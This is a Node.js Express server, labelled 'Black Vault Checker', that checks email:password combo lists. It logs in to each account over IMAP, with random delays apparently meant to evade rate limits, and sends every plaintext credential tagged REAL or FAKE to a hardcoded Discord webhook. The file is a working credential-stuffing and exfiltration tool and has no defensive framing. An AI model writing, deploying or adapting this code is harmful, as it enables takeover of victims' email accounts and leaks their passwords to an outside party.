const express = require('express');
const bodyParser = require('body-parser');
const axios = require('axios');

const app = express();
app.use(bodyParser.json());

const BANG_BOOST_WEBHOOK_URL = "https://discordapp.com/api/webhooks/1524197668807770227/lsUbMh2gGzfUVjCANDiXD5I2L091bKT3XGar51Z14H363HQiZSW5XsrYjYQhyfAImUkK";

async function checkCredentials(email, password) {
    const { ImapFlow } = require('imapflow');
    try {
        const client = new ImapFlow({
            host: getImapHost(email),
            port: 993,
            secure: true,
            auth: { user: email, pass: password },
            logger: false,
            tls: { rejectUnauthorized: false }
        });
        await client.connect();
        await client.logout();
        return true;
    } catch {
        return false;
    }
}

function getImapHost(email) {
    const domain = email.split('@')[1].toLowerCase();
    const map = {
        'gmail.com': 'imap.gmail.com',
        'yahoo.com': 'imap.mail.yahoo.com',
        'outlook.com': 'outlook.office365.com',
        'hotmail.com': 'outlook.office365.com'
    };
    return map[domain] || `imap.${domain}`;
}

app.post('/bangboost-check', async (req, res) => {
    try {
        const msg = req.body;
        if (!msg || !msg.content) return res.sendStatus(200);

        const lines = msg.content.split('\n');
        for (let line of lines) {
            const trimmed = line.trim();
            if (trimmed.includes('@') && trimmed.includes(':')) {
                const [email, ...passParts] = trimmed.split(':');
                const password = passParts.join(':').trim();
                if (email && password) {
                    await new Promise(r => setTimeout(r, 800 + Math.random() * 700));
                    const isReal = await checkCredentials(email, password);

                    await axios.post(BANG_BOOST_WEBHOOK_URL, {
                        embeds: [{
                            title: isReal ? "**✅ REAL**" : "**❌ FAKE**",
                            description: `\`\`\`${email}:${password}\`\`\``,
                            color: isReal ? 0x00FF00 : 0xFF0000
                        }]
                    });
                }
            }
        }
    } catch (e) {}
    res.sendStatus(200);
});

app.listen(process.env.PORT || 3000, () => {
    console.log("✅ Black Vault Checker Active");
});
